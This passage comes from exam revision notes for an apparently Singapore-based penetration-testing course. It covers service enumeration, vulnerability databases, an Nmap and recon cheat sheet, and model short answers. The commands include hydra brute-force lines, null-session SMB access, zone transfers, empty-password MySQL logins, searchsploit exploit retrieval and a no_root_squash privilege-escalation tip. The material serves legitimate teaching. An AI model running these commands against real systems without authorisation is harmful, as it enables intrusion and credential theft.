| **SMB** | **445** (139 NetBIOS) | **`smbclient -L //IP -N`**, connect to shares, `smbget` to download; **`enum4linux -a IP`** for users/shares/policy; **Metasploit `smb_login` / `smbclient` modules**; brute-force with **hydra** | **Null sessions**, **share permissions**, **SMBv1**, mounting shares (`mount -t cifs`), **`/etc/samba/smb.conf`** |
| **Telnet** | **23** | **`telnet IP`**, **`nc IP 23`** → **banner grab**, then try credentials | **Cleartext protocol** — you can often **sniff the credentials**, or **log in with default/weak creds**. Finding `telnet` open at all is a **finding** |
| **FTP** | **21** | **`ftp IP`**, try **`anonymous`**, list and download; `nmap --script ftp-anon` | **Anonymous login**, **writable directories**, **cleartext credentials**, FTP **bounce** |

**Concept to carry into the exam:** each of these is **an enumeration + weak-credential target**; the exam wants you to know **which port, which tool, what it exposes**.

### 7.3 Network Services 2 (NFS, SMTP, MySQL)

| Service | Port | What you do | Key concepts |
|---|---|---|---|
| **NFS** | **2049** (+ rpcbind **111**) | **`showmount -e IP`** → **exported shares**; **`mount -t nfs IP:/share /mnt`** → browse **as your own UID**; `nmap --script nfs-ls,nfs-showmount,nfs-statfs` | **No authentication** — access is **by UID/GID**; ⭐ **`no_root_squash`** lets a **root** client write **root-owned** files (e.g. **`authorized_keys`, SUID binaries**) → **privilege escalation** |
| **SMTP** | **25** | **`smtp-user-enum -M VRFY -U list -t IP`**, `-M RCPT`, `-M EXPN`; `nmap --script smtp-enum-users,smtp-commands,smtp-open-relay` | **User enumeration** (250 exists / 550 no), **open relay**, **cleartext**, banner = mail server version |
| **MySQL** | **3306** | **`mysql -h IP -u root -p`**; `nmap --script mysql-enum,mysql-info,mysql-empty-password`; **`sqsh -S IP -U user -P pass`** | **Default/empty root password**, **remote root login**, reading **`mysql.user`** hashes, **`LOAD_FILE`/`INTO OUTFILE`** for file read/write |

**Bash one-liners that appear in this room:** `showmount -e`, `mount -t nfs`, `hydra -l user -P wordlist smtp://IP`, `mysql -h IP -u root`, `sqsh -S IP -U root -P ''`.

### 7.4 Understanding Vulnerability Databases

| Term | Meaning |
|---|---|
| **CVE** (Common Vulnerabilities and Exposures) | A **unique identifier** for a publicly known vulnerability: **`CVE-YYYY-NNNNN`**. It is an **ID, not a severity score** |
| **NVD** (National Vulnerability Database) | **NIST's** enrichment of CVE — adds **CVSS scores**, **CWE weakness classification**, **CPE applicability**, references |
| **CVSS** | **Severity score 0.0–10.0** from **base metrics**: **AV** Attack Vector, **AC** Attack Complexity, **PR** Privileges Required, **UI** User Interaction, **S** Scope, **C** Confidentiality, **I** Integrity, **A** Availability |
| **CVSS bands** | **0.0 None · 0.1–3.9 Low · 4.0–6.9 Medium · 7.0–8.9 High · 9.0–10.0 Critical** |
| **CWE** | **Weakness TYPE / class** (e.g. **CWE-79 XSS**, **CWE-89 SQLi**) — describes the *kind* of flaw, not one instance |
| **Exploit-DB** | Public **exploit code** archive; also hosts the **Google Hacking Database** |
| **Vendor advisories** | Microsoft MS/MSRC, Cisco, Red Hat — authoritative for **their** products |
| **Why they matter** | A scan **produces versions**; the **database turns a version into a known weakness** → **this is exactly the "vulnerability scanning" stage of L06** |

⭐ **Chain to remember: fingerprint a service → look up its version in CVE/NVD → get CVSS severity → find the exploit in Exploit-DB → rank the finding.**

```bash
searchsploit apache 2.4.49
searchsploit -w openssh 7.2      # show the Exploit-DB URL
searchsploit -m 50383            # copy the exploit locally
searchsploit --nmap scan.xml     # map scan results to exploits
```

### 7.5 Vulnerability Scanning Tools

| Tool | What it is | Notes for the exam |
|---|---|---|
| **Nmap NSE `vuln` scripts** | `nmap --script vuln -sV target` | Script categories: **auth, broadcast, brute, default, discovery, dos, exploit, external, fuzzer, intrusive, malware, safe, version, vuln**. `vuln` is **intrusive** |
| **Nessus** | Commercial **vulnerability scanner** (Tenable), web UI on **port 8834** | **Credentialed vs uncredentialed** scans; **policy**-based; produces **severity-ranked** reports. The L06 slide names **Nessus** as the classic VA tool |
| **OpenVAS / GVM** | **Open-source** vulnerability scanner (Greenbone), web UI on **port 9392** | Same job as Nessus, free; **feeds/targets/tasks** workflow |
| **Nikto** | **Web server scanner** | `nikto -h http://IP`, `-ssl`, `-Cgidirs all`. Finds **dangerous files, outdated server versions, misconfigurations, missing security headers** — ⭐ **NOT a general host scanner, and NOT stealthy** |

```bash
nmap -sV --script vuln 192.168.1.10
nikto -h http://192.168.1.10
nikto -h https://192.168.1.10 -ssl
```
⭐ **Remember the distinction the lecture makes:** scanners **report candidates with FALSE POSITIVES**; **a VA lists weaknesses, it does NOT exploit them** — **exploitation is the pentest**.

---

## 8. COMMAND CHEAT SHEET (weeks 1–6 combined)

### 8.1 Linux (Week 1–2)
```bash
pwd ; ls -la ; cd /var/log                 # navigate
cat /etc/passwd ; less /var/log/syslog     # read
find / -name "*.txt" 2>/dev/null           # find
find / -perm -4000 -type f 2>/dev/null     # SUID binaries
grep -rn "password" /etc 2>/dev/null       # search contents
wc -l file ; sort file | uniq -c           # count / dedupe
cut -d: -f1 /etc/passwd ; awk -F: '{print $1}' /etc/passwd
sed -n '5p' file ; sed -i 's/old/new/g' f  # sed
md5sum file ; md5sum -c file.md5           # integrity
sha256sum file
chmod 755 f ; chmod o+w f ; chown user:group f ; chmod u+s f
id ; whoami ; sudo -l                      # identity / privesc check
ps aux ; top ; pgrep -a sshd ; kill -9 PID
ss -tulnp ; systemctl status ssh ; service ssh start
crontab -l ; cat /etc/crontab ; ls /etc/cron.*/
screen -ls ; screen -r work ; screen -X -S work kill
ssh user@host ; scp f user@host:/tmp/ ; ssh-keygen -t ed25519
python3 -m http.server 8000 ; wget URL ; curl -O URL
sudo apt update ; sudo apt install nmap ; sudo apt remove --purge pkg
```

### 8.2 Passive recon (Week 4)
```bash
whois example.com
curl -s https://rdap.apnic.net/ip/202.12.95.1 | jq
dig example.com ; dig example.com MX ; dig example.com TXT ; dig example.com NS
dig +short example.com ; dig -x 202.12.95.1 ; dig @8.8.8.8 example.com
nslookup example.com ; host example.com
theHarvester -d example.com -b all
# Google dorks:  site:  filetype:  intitle:  inurl:  intext:  -site:  "..."  | 
# crt.sh:        https://crt.sh/?q=%25.example.com
# Wayback:      https://web.archive.org/web/*/example.com/*
```

### 8.3 Active recon / Nmap (Weeks 4–6)
```bash
# --- host discovery ---
nmap -sn 192.168.1.0/24                  # ping scan, no ports
nmap -sn -PS22,80,443 -PA80 -PE -PP 10.0.0.0/24
nmap -Pn 10.0.0.5                        # treat as up, skip discovery
nmap -sL 10.0.0.0/24                     # list scan, resolve only
netdiscover -r 192.168.1.0/24            # ARP sweep (active)
netdiscover -p                           # ARP listen only (passive)
arp-scan -l                              # ARP sweep + vendor lookup
traceroute example.com ; traceroute -T -p 443 example.com
hping3 -S -p 80 192.168.1.10             # custom packet
tcpdump -i eth0 -n port 445 -w scan.pcap # verify with sniffer

# --- port / service ---
nmap 192.168.1.10                        # top 1000 TCP ports (SYN if root)
nmap -sT 192.168.1.10                    # connect scan, no privileges
nmap -sS 192.168.1.10                    # SYN half-open
nmap -sU -p 53,161 192.168.1.10          # UDP
nmap -sF / -sX / -sN 192.168.1.10        # FIN / XMAS / NULL
nmap -sA 192.168.1.10                    # ACK -> maps firewall
nmap -sW 192.168.1.10                    # window
nmap -sI ZOMBIE 192.168.1.10             # idle (zombie does the talking)
nmap -sO 192.168.1.10                    # IP protocol scan
nmap -F 192.168.1.10                     # fast: top 100
nmap -p- 192.168.1.10                    # all 65535 TCP ports
nmap -p 22,80,443 -p 1-1024 192.168.1.10
nmap --top-ports 20 192.168.1.10
nmap -sV 192.168.1.10                    # version detection
nmap -O --osscan-guess 192.168.1.10      # OS fingerprint
nmap -A 192.168.1.10                     # OS + version + scripts + traceroute
nmap -sC 192.168.1.10                    # default NSE scripts
nmap --script vuln -sV 192.168.1.10      # NSE vuln category
nmap -T4 192.168.1.10                    # timing (T0 paranoid .. T5 insane)
nmap -oN out.txt / -oX out.xml / -oG out.gnmap / -oA all
```

### 8.4 Enumeration (Week 5)
```bash
# DNS
dig axfr @ns1.example.com example.com
dnsrecon -d example.com -t std|axfr|brt|rvl
dnsenum example.com ; fierce --domain example.com

# SMB (445 / 139)
nbtscan 192.168.1.0/24
enum4linux-ng -A 192.168.1.10
enum4linux-ng -A -R 192.168.1.10          # + RID cycling
smbclient -L //192.168.1.10 -N
smbclient //192.168.1.10/share -N
smbget -R smb://192.168.1.10/share
nxc smb 192.168.1.10 -u '' -p ''
nmap --script smb-os-discovery,smb-enum-shares,smb-enum-users -p445 192.168.1.10
nmap --script smb-vuln-ms17-010 -p445 192.168.1.10

# SNMP (UDP 161)
onesixtyone -c communities.txt 192.168.1.10
snmpwalk -v2c -c public 192.168.1.10
snmp-check 192.168.1.10 -c public
nmap -sU -p161 --script snmp-info,snmp-brute 192.168.1.10

# SMTP (25)
smtp-user-enum -M VRFY -U users.txt -t 192.168.1.10
smtp-user-enum -M RCPT -U users.txt -D example.com -t 192.168.1.10
nmap --script smtp-commands,smtp-enum-users,smtp-open-relay -p25 192.168.1.10

# NFS (2049 / 111) / MySQL (3306) / Telnet (23) / FTP (21)
showmount -e 192.168.1.10
mount -t nfs 192.168.1.10:/export /mnt
mysql -h 192.168.1.10 -u root -p
sqsh -S 192.168.1.10 -U root -P ''
telnet 192.168.1.10 ; nc -nv 192.168.1.10 23
ftp 192.168.1.10                        # try anonymous / anonymous

# brute force (authorised only)
hydra -l admin -P rockyou.txt ssh://192.168.1.10
hydra -l user -P rockyou.txt ftp://192.168.1.10
```

### 8.5 Vulnerability scanning (Week 6)
```bash
nmap -sV --script vuln 192.168.1.10
nikto -h http://192.168.1.10 ; nikto -h https://192.168.1.10 -ssl
searchsploit apache 2.4.49 ; searchsploit -m 50383 ; searchsploit --nmap scan.xml
# Nessus  -> https://127.0.0.1:8834
# OpenVAS -> https://127.0.0.1:9392
```

---

## 9. RAPID-FIRE NUMBERS & FACTS (last-30-minutes revision)

### Weeks 1–2
| Fact | Value |
|---|---|
| Risk | **likelihood × impact** |
| Pentest size guide | **20 IPs ≈ 10–15 man-days** |
| Critical finding notification | **within 24 hours** |
| CMA s3 first offence | **$5,000 and/or 2 years** |
| CMA protected computers | **$100,000 and/or 20 years** |
| CSA licensing start | **11 April 2022** |
| Unlicensed pentest penalty | **$50,000 and/or 2 years** |
| Engagement records retained | **3 years** |
| Cyber Trust / ISO 27001 deadline | **31 December 2026** |
| Kill Chain steps | **7** |
| ATT&CK tactics (v19) | **15** (was 14 before April 2026) |
| ATT&CK tactic split in v19 | **Defense Evasion → Stealth + Defense Impairment** |
| CEH lifecycle phases | **5** (recon, scanning, gaining, maintaining, covering) |
| Attack classes | **5** (passive, active, close-in, insider, distribution) |
| Time to hand-off to 2nd group | **22 seconds** (8 h in 2022) |
| Breakout time | **29 minutes** (fastest **27 s**) |
| Median dwell time | **14 days** (**122 days** espionage) |
| Found by the org itself | **52%** (up from 43%) |
| NIST CSF 2.0 functions | **6** — Govern + Identify, Protect, Detect, Respond, Recover |
| Cyber Essentials | **5** — Measure, Secure, Update, Backup, Respond |
| Patch window (Essential Eight) | **48 hours** for critical vulns in internet-facing services |
| MFA risk reduction | **99.22%** (Microsoft) |
| Detections with no malware | **82%** (CrowdStrike) |
| Log retention | **beyond 90 days**; one backdoor hid **~400 days** |
| AI in techniques (median attacker) | **15** documented techniques |
| Automated end-to-end attacks | unlikely before **2027** (UK NCSC) |
| Exploited vulns share | **31%** (**42% APAC**) — overtook stolen creds |
| Third-party involvement | **48%** of breaches; only **23%** fixed MFA |
| Credential abuse | **13%** (**25% APAC**) |
| Phishing share of intrusion routes | ~**60%** (ENISA) |
| Singapore 2025 | **165** ransomware cases; ~**4,800** phishing; **6,264** phishing scam cases; ~**S$39.9M** |
| Self-effected transfers | **81.8%** of SG scams |
| Tech support fraud | **> US$2.1 B** (3rd largest) |
| BEC losses 2025 | **> US$3 B** |
| UNC3886 | named **18 Jul 2025**, disclosed **9 Feb 2026**, **all 4 SG telcos**, **zero-day**, **rootkits**, **100+ defenders / 11+ months** |
| OWASP Top 10:2025 | **A01 Broken Access Control**, **A03 Software Supply Chain Failures** |

### Weeks 4–6
| Fact | Value |
|---|---|
| Wayback Machine | **1 trillion** pages (Oct 2025) |
| GHDB | Johnny Long **2000**; moved to **OffSec Nov 2010** |
| Retired Google operators | **`link:` (2017)**, **`cache:` (Sept 2024)** |
| RDAP for gTLDs | definitive **since 28 Jan 2025** via ICANN |
| Registrant contact hidden | **Registration Data Policy, 21 Aug 2025** |
| .sg registry | **SGNIC**; nyp.edu.sg via **GovTech** registrar, **Akamai** NS, **DNSSEC** |
| NYP range | **202.12.94.0/23** (512 addr), **AS17617** |
| Fastly range | **151.101.0.0/16**, **AS54113** (a **provider's** range, not the client's) |
| CT RFCs | **6962** → **v2.0 RFC 9162** |
| zonetransfer.me | **172 certs** name only **2 hosts**; zone has **40+**; AXFR returns **52 records** |
| **WHOIS** | **RFC 3912**, **TCP port 43**; maintained by the **registrar** |
| **FTP** | **21** control, **20** data (active); **two channels**; active = client listens, passive = server listens |
| **NFS** | **2049** (+ **111** rpcbind); **no password**, access by **UID/GID**; `root_squash` maps root → **nfsnobody** |
| **MySQL** | **3306**; **SCHEMA = DATABASE** in MySQL |
| **enum4linux flags** | **-U** users · **-M** machines · **-N** namelist · **-S** shares · **-P** password policy · **-G** groups · **-a** all |
| **Nmap flag counts** | NULL **0** · FIN **1** · XMAS **3** · Maimon **2** · ACK **1** · Window **1** |
| **ICMP echo / timestamp / mask** | **8→0** / **13→14** / **17→18** (both deprecated by **RFC 6918, 2013**) |
| TTL expiry reply | **ICMP type 11** (time exceeded) |
| Filtered ICMP codes | **type 3, codes 1, 2, 3, 9, 10, 13** |
| UDP closed reply | **type 3, code 3** |
| Directed broadcast drop | **RFC 2644 (1999)** |
| /24 usable hosts | **254** |
| IPv6 /48 | **2⁸⁰** addresses (cannot sweep) |
| NBT ports | **UDP 137–138, TCP 139** |
| SMB direct hosting | **TCP 445** |
| SNMP | **UDP 161**; defaults **public** (RO) / **private** (RW) |
| SMTP | **25**; VRFY/EXPN → **252**; RCPT → **250 / 550** |
| Port ranges | **0–1023** system · **1024–49151** user · **49152–65535** dynamic |
| TCP flags | **8** (SYN, ACK, FIN, RST, URG, PSH, CWR, ECE) |
| Port states | **6** (open, closed, filtered, unfiltered, open\|filtered, closed\|filtered) |
| Nmap default scan | **top 1,000 ports** → **~93% TCP, ~49% UDP**; top 100 → **78% TCP** |
| masscan | internet in **< 5 min** at **10 M pps**; **default 100 pps** |
| UDP worst case | 65,536 ports at 1 ICMP error/s = **> 18 hours** |
| Idle scan IPID | **+1 closed/filtered, +2 open** |
| IP protocol scan | **all 256** protocol numbers |
| PhoneSweep | **1998**, first commercial war dialer, **300+** system types |
| CVSS bands | **0.1–3.9 Low · 4.0–6.9 Med · 7.0–8.9 High · 9.0–10.0 Critical** |
| CVE format | **CVE-YYYY-NNNNN** |

---

## 10. ⚠️ THE TRAP LIST — the 20 mistakes most likely to cost you marks

1. **Black box ≠ black hat.** Hats = people (permission); boxes = tests (knowledge).
2. **Grey box ≠ internal test.** Knowledge ≠ location.
3. **VA does NOT exploit; PT does; audit neither, and only the audit reviews policies.**
4. **A pentester never fixes, never implements, never accepts the risk.**
5. **A VDP gives NO permission to test.** Only a bug bounty, within scope, does.
6. **"In scope" is narrow**: permission for the web server ≠ permission for the mail server (CMA s2(5) "of the kind in question").
7. **Only WHITE hat has authorisation.** Good intentions ≠ permission.
8. **Passive vs active = did you touch the target?** A DNS lookup through a resolver is passive; a zone transfer attempt is active.
9. **Filtered ≠ closed and ≠ safe.** Filtered = unknown; only a **RST** proves closed.
10. **FIN/NULL/XMAS report `open|filtered`, never `open`.** Silence = open OR filtered.
11. **FIN/NULL/XMAS fail on Windows** — every port looks closed. Trust the SYN scan.
12. **ACK never finds an open port** — it maps the firewall (unfiltered vs filtered).
13. **Window and Idle depend on quirks** — cross-check before believing them.
14. **`-sT` needs no privileges but logs; `-sS` needs raw packets and logs less — but IS detectable.**
15. **CIFS is a dialect of SMB, not a separate protocol.** SMB direct hosting = 445, NBT = 137–139.
16. **A null session is an SMB weakness, not NetBIOS.** `IPC$` + empty creds.
17. **SNMPv1/v2c community strings are PLAIN TEXT** (`public`/`private`); only **v3 authPriv** encrypts.
18. **Port numbers are a convention** — a service can run on any port, so version detection matters.
19. **Scanners produce FALSE POSITIVES; scanning ≠ vulnerability identification** (NIST's own distinction).
20. **A tester never deletes the client's logs** — and if you find someone else's backdoor, **STOP and escalate**, don't delete.

---

## 10.5 ⭐ OBSERVED SAQ SHAPES — fill these in, don't memorise essays

Four shapes have now been reported. Each is worth 7 marks, which means **7 separable points**. Below is each shape with its likely mark split and a skeleton you can pour content into.

---

### Shape A — "Compare reconnaissance and scanning" (reported twice — highest probability)

**Reported wording:** *"My SAQ first question is about reconnaissance and scanning — ask you the objectives of both, then what information is gathered, then describe 2 tools used in any of these 2 phases."*
**Alternative wording:** *"Explain these two phases. How do these two phases help future phases like vulnerability analysis and exploitation? Name 2 tools/techniques used in each phase."*

**Likely mark split:** objectives ×2 · information gathered ×2 · tools ×2 · link to later phases ×1

**Skeleton:**

| Part | What to write | Marks |
|---|---|---|
| **1. Define both** | **Reconnaissance** = the preliminary survey of the target that gathers information **before** any attack (L02/L04). **Scanning** = probing the live hosts found by recon to discover **what they offer** — ports, services, versions, weaknesses (L06). One line each, using the lecture wording | 1 |
| **2. Objective of recon** | **Find the entry points** (physical, electronic, human), **learn the organisation** (people, structure, the words it uses), **map the technical side** (domains, address ranges, servers, services), and **spot weak points** — a habit, a forgotten server, an old system. Also: **find patterns of behaviour** that point to a flaw | 1 |
| **3. Objective of scanning** | **Verify the host exists**, **find ports that accept connections**, and **name the service behind each port**. NIST's split is the key sentence: port scanners *"identify active hosts, operating systems, ports, services, and applications"* but **"do not identify vulnerabilities"** — scanning produces **facts**, a later step **judges** them | 1 |
| **4. Information gathered by recon** | Domains and **address ranges**, **subdomain names**, **people** (names, roles, email patterns), **providers** (DNS host, mail host, cloud services), **technology in use** from job ads and error pages, **leaked documents** from search engines and archives | 1 |
| **5. Information gathered by scanning** | **Live hosts**, **open/closed/filtered ports**, **service names and versions**, **OS guess**, and from the results, **candidate weaknesses** | 1 |
| **6. Two tools per phase** | Recon: **`whois`/RDAP** (registrar, name servers, dates) and **`crt.sh`** (subdomains from certificate logs) — or **theHarvester** and **the Wayback Machine**. Scanning: **`nmap`** (host discovery, ports, `-sV`) and **`dnsrecon`/`dig`** (DNS enumeration, `axfr`) | 1 |
| **7. How they feed later phases** | Recon **gives the scope and the names**: the domain found passively tells you which servers to scan, and staff names feed social engineering and password guessing. Scanning **gives the targets and the version numbers**: the open ports tell enumeration what to interrogate, and the **service versions are exactly what the vulnerability scan compares against known weaknesses** (CVE/NVD). Exploitation then uses that version → exploit chain. **Every phase feeds the next**, which is why L02 says *"each new foothold starts the cycle again"* | 1 |

> **Trap:** don't blur the two. **Recon answers "what exists and who works there"; scanning answers "what is open and what runs".** If you write "scanning finds information about the target" you have merged them and lose the comparison marks.

---

### Shape B — "Explain this command line, part by part" (reported twice — highest probability)

**Reported wording:** *"Give me 1 Linux command line … mine is about `grep` and `tr` … ask you the reason for each part of the code … then the last part is a scenario about the Linux line."*
**Reported command:** `grep ??? | tr -d > some_file_name.txt` → *"ask you what `???` and `-d` means."*

**Likely mark split:** per-token meaning ×4–5 · purpose of the whole line ×1 · scenario/adaptation ×1–2

**Answer the reported example like this:**

| Token | What it means |
|---|---|
| `grep` | Search a file or standard input and **print every line that contains the pattern**. Case-sensitive by default |
| `???` | **The SET (or character class) that `tr` deletes.** It is **not** a grep pattern when it sits after `tr -d` — it is the list of characters to remove, e.g. `'[:punct:]'` (all punctuation), `'0-9'` (digits), `'{}'` (the brace characters). Classes must be **quoted** so the shell doesn't expand the brackets |
| `\|` (pipe) | Sends the **standard output of `grep`** into the **standard input of `tr`** — no temporary file |
| `tr` | **Translate** characters: reads **standard input only**, and maps each character in SET1 to the character in the same position of SET2 |
| `-d` | **Delete mode.** Instead of translating, `tr` **removes every occurrence of the characters in the set**. With `-d` you supply **one set, not two** |
| `>` | **Redirect standard output** to a file, **overwriting** it (use `>>` to append) |
| `some_file_name.txt` | The output file that receives the result |

**Whole-line purpose:** *filter the lines that contain the pattern, strip the requested characters out of them, and save the cleaned result to a file.*

**Scenario you must be ready for (the "last part"):**
- **"Make it count instead of save."** → `grep -c "pattern" file` (the `-c` flag prints the **number of matching lines**, not the lines), or `grep "pattern" file | wc -l`.
- **"Make it case-insensitive."** → add **`-i`** to `grep`.
- **"Search every file in a directory."** → `grep -r "pattern" dir/`, or `grep "pattern" dir/*`.
- **"Uppercase it instead of deleting."** → `tr '[:lower:]' '[:upper:]' < file > out`.
- **"Replace a word rather than characters."** → `tr` **cannot** do this — **use `sed 's/OLD/NEW/g' file`**, because `tr` only maps **single characters**, never strings.
- **"Hide the errors."** → `2>/dev/null` (sends **standard error**, file descriptor 2, to the null device).

> **The mark-winning sentence:** *`tr` works on **single characters**; `sed` works on **strings**.* That single distinction is why both appear in the Week 2 lab.

---

### Shape C — "Explain this Nmap command and its output"

**Reported wording:** command shown as `nmap -Pn -sC -sV 10.2.3.4`, output shown, then:
1. *"Explain `-Pn`, `-sC` and `-sV`"*
2. *"Name two processes and respective port number that a pentester would be attracted to"*
3. *"Write code for enumeration"*

**Likely mark split:** three flags ×3 · two services+ports ×2 · enumeration command ×1–2

**Flag answers:**

| Flag | Meaning | Why it matters |
|---|---|---|
| **`-Pn`** | **Skip host discovery** — treat every target as **up** | Many hosts and firewalls **drop ICMP**, so a normal ping scan reports them down. `-Pn` scans anyway. **Cost:** slower, noisier — you probe dead addresses |
| **`-sC`** | Run the **default NSE script set** (same as `--script default`) | Adds **safe, non-intrusive** checks: banners, service titles, TLS info, SMB/HTTP basics. It is **"default", not "vuln"** — `--script vuln` is the intrusive one |
| **`-sV`** | **Service/version detection** | Probes open ports to learn **the service and its version** — and an admin may run a service on an **alternative port**, so the port number alone lies. **This is the output the vulnerability scan compares against CVE/NVD** |

**Two services a pentester would be attracted to (pick any two, name port + why):**

| Service | Port | Why it attracts a pentester |
|---|---|---|
| **SMB** | **445** (NetBIOS 137–139) | **Null sessions** list users/groups/shares/password policy; **guest shares** expose files; **RID cycling** enumerates accounts; **relay** if signing is off; **MS17-010 / EternalBlue** gives code execution with no login |
| **Telnet** | **23** | **Cleartext** — credentials can be sniffed; weak/default logins; **"backdoor"-style hidden services** on non-standard ports |
| **FTP** | **21** | **Anonymous login**, **writable directories**, cleartext credentials, **bounce** |
| **SSH** | **22** | Legitimate remote access worth **brute-forcing** once a username is known; old versions have known CVEs |
| **RDP** | **3389** | Exposed remote desktop → credential attacks, BlueKeep-class flaws |
| **MySQL** | **3306** | **Default/empty root password**, remote root login, hash dump then crack |
| **NFS** | **2049** | **No authentication** — access by **UID/GID**; **`no_root_squash`** lets you write **SUID** files → root |
| **SMTP** | **25** | **User enumeration** via VRFY/EXPN/RCPT TO → valid usernames for password attacks |
| **HTTP/HTTPS** | **80 / 443** | Web app attack surface, directory listings, `nikto` findings |

**"Write code for enumeration" — pick the command that matches the service in the output.** This is where you must not freeze:

```bash
# SMB (445 / 139) seen in the scan
enum4linux-ng -A 10.2.3.4
smbclient -L //10.2.3.4 -N

# NFS (2049)
showmount -e 10.2.3.4

# SMTP (25)
smtp-user-enum -M VRFY -U /usr/share/wordlists/users.txt -t 10.2.3.4

# MySQL (3306)
mysql -h 10.2.3.4 -u root -p

# DNS (53)
dig axfr @10.2.3.4 example.com
dnsrecon -d example.com -t std,axfr

# Generic: enumerate every service version-detection found
nmap -Pn -sV -sC -p 22,80,445,3306 --script "default and not intrusive" 10.2.3.4
```

> **Safe generic answer if you can't tell what they want:** *"`nmap -sV -sC -p- <IP>` to identify every service and its version, then a service-specific enumerator — `enum4linux-ng -A` for SMB, `showmount -e` for NFS, `smtp-user-enum` for SMTP, `dnsrecon` for DNS — because enumeration turns 'this port is open' into 'these are the users and shares behind it'."*

---

### Shape D — "Methodology phases, one tool each"

**Reported wording:** *"Methodology like the gaining access / recon type thing, and you just need to explain and give one common tool."*

**The five phases (CEH)** — one line each + one tool:

| # | Phase | One-line explanation | Common tool |
|---|---|---|---|
| 1 | **Reconnaissance** | Gather information about the target **before touching it** — passive first, then active | `whois`, `dig`, **theHarvester**, `crt.sh` |
| 2 | **Scanning** | Probe live hosts for **open ports, services and versions**, and enumerate what each service exposes | **`nmap`**, `dnsrecon`, `enum4linux-ng` |
| 3 | **Gaining access** | **Exploit** a weakness to run code, steal credentials or escalate privilege | **Metasploit**, `hydra`, `searchsploit` |
| 4 | **Maintaining access** | Keep a foothold through reboots and password changes, and move laterally | Meterpreter, `crontab`, backdoors |
| 5 | **Covering tracks** | Hide the evidence — clear logs, disable controls, blend in | `wevtutil`, log wiping, **living off the land** |

⭐ **Add the tester's caveat for the extra mark:** an **authorised tester behaves differently in every phase** — proves the flaw with a **minimum-data PoC**, **records every account and tool**, **removes them at the end**, and **never destroys the client's logs**. Attacker and tester follow the same five phases; only the conduct differs.

---

### The "name 2 tools" ammunition table — memorise this column

| Phase | Tool 1 → what you get | Tool 2 → what you get |
|---|---|---|
| **Passive recon** | **`whois` / RDAP** → registrar, dates, **name servers**, DNSSEC | **`crt.sh`** → **subdomain names** from public certificate logs, no packet sent |
| **Passive recon (alt)** | **theHarvester** → emails, hosts, subdomains from search engines, CT logs, passive DNS | **Wayback Machine** → past versions of a site, removed pages, old technology |
| **Active recon** | **`nmap -sn`** → live hosts (ICMP echo, TCP SYN/ACK, timestamp; **ARP on the LAN**) | **`traceroute`** → the path and where filtering starts (**TTL**, ICMP type 11) |
| **DNS enumeration** | **`dig`** → any record type from any server, **`axfr`** for a zone transfer | **`dnsrecon`** → std/axfr/brute force/reverse sweep/CT in one tool |
| **SMB enumeration** | **`enum4linux-ng`** → users, groups, **shares, password policy**, OS | **`smbclient`** → connect and **list/download** the shares |
| **SNMP enumeration** | **`onesixtyone`** → guesses **community strings** | **`snmpwalk` / `snmp-check`** → sysDescr, interfaces, routes, users |
| **SMTP enumeration** | **`smtp-user-enum`** → VRFY/EXPN/**RCPT TO** user list | **Metasploit `smtp_enum`** → same, automated with a wordlist |
| **Vulnerability scanning** | **`nmap --script vuln`** → NSE checks against versions | **Nessus / OpenVAS** → full VA report, credentialed or not |
| **Web scanning** | **`nikto`** → dangerous files, outdated server, missing headers | **`nmap --script http-*`** |

---

### How to actually earn 7/7 in six minutes

1. **Count the sub-questions in the prompt.** "Explain X, describe 2 tools, and say why it matters" = **4 deliverables**. Write a heading for each — markers tick boxes.
2. **Use the lecture's exact vocabulary once per point.** *"Breadth vs depth"*, *"of the kind in question"*, *"valid usernames are half of a login"*, *"open|filtered means unknown"*. Precise terms read as knowledge.
3. **Name a tool AND what it gives.** "`crt.sh`" scores 1; "`crt.sh`, which lists subdomains from public certificate logs" scores the point reliably.
4. **Never leave a sub-question blank.** A one-line answer is 1 mark; a blank is 0.
5. **If asked to "write code", write a real command with a real path/wordlist** — `enum4linux-ng -A 10.2.3.4` beats "use enum4linux on the target".

---

## 11. SAQ BANK — 8 practice questions with model answers

> The paper has **2 × 7-mark SAQ**. These are the eight highest-probability shapes. Practise writing each in **~12 minutes, 7 clear points**.

---

### SAQ 1 — Vulnerability assessment vs penetration test vs security audit
**Question:** *Explain the difference between a vulnerability assessment, a penetration test and a security audit, and state when a client would commission each. (7)**

**Model answer**
1. **Definition.** A vulnerability assessment finds as many weaknesses as possible — it is about **breadth**. A penetration test proves those weaknesses **can be exploited** and shows the **impact** — it is about **depth**. A security audit is an independent, evidence-based check of **conformance** against a standard, regulation or policy.
2. **Method.** A VA is **mostly automated scanning** validated by specialists. A PT uses **automated tools plus manual work**, custom scripts and real attacker **TTPs**, and **chains** small weaknesses. An audit gathers **evidence from interviews, documents and records**, not from attacking anything.
3. **Exploitation.** **Only the pentest exploits.** A VA produces minimal proof of concept; an audit does not touch systems at all.
4. **Scope of review.** A VA is **technical only** — reviewing policies and procedures belongs to the **audit**, not the VA. This is the clearest dividing line.
5. **Output.** VA → a **prioritised vulnerability list** with open ports and weak configurations. PT → **exploited findings, the attack path, impact and fixes**. Audit → **conformance or gaps** against the criteria.
6. **When each is used.** VA for **continuous, monthly** hygiene and to feed the vulnerability-management process; PT **yearly or after a major change** (MAS TRM), and before go-live; audit for **certification** (ISO/IEC 27001) or regulator assurance.
7. **How they combine.** They are complementary, not alternatives — **regular scanning interspersed with periodic penetration testing** (NIST SP 800-115), plus an audit for certification. The VA finds the doors, the PT proves someone can walk through them, and the audit proves the organisation is doing what it said it would.

---

### SAQ 2 — The five classes of attack
**Question:** *Describe the five classes of attack, giving an example and the type of test used to simulate each. (7)**

**Model answer**
1. **Passive** — the attacker only watches and changes nothing, e.g. **sniffing unencrypted traffic**. It threatens **confidentiality**, and is **hard to detect** because nothing is modified. Simulated by **passive reconnaissance**; **encryption** is the defence. It is low-risk for the client but still needs permission.
2. **Active** — the attacker changes data or disrupts a system, e.g. **SQL injection that alters records** or exploiting an unpatched VPN. It harms **integrity and availability**, and often confidentiality. It leaves **traces**, so it is more detectable. Simulated by **most penetration tests**; DoS on production is normally excluded from the RoE.
3. **Close-in** — the attacker is physically near the target or its people: **shoulder surfing, dumpster diving, tailgating**. It targets **people and physical security**, not software. Simulated only in an agreed **red-team** exercise with explicit written authorisation; a normal pentest does not test physical security.
4. **Insider** — someone with **legitimate access misuses it**, e.g. stealing data or planting a keylogger. The impact can be any of confidentiality, integrity or availability. Simulated by an **internal or grey-box test starting with a normal user's access**; the accidental version is "shadow AI" — staff pasting source code into non-corporate AI accounts.
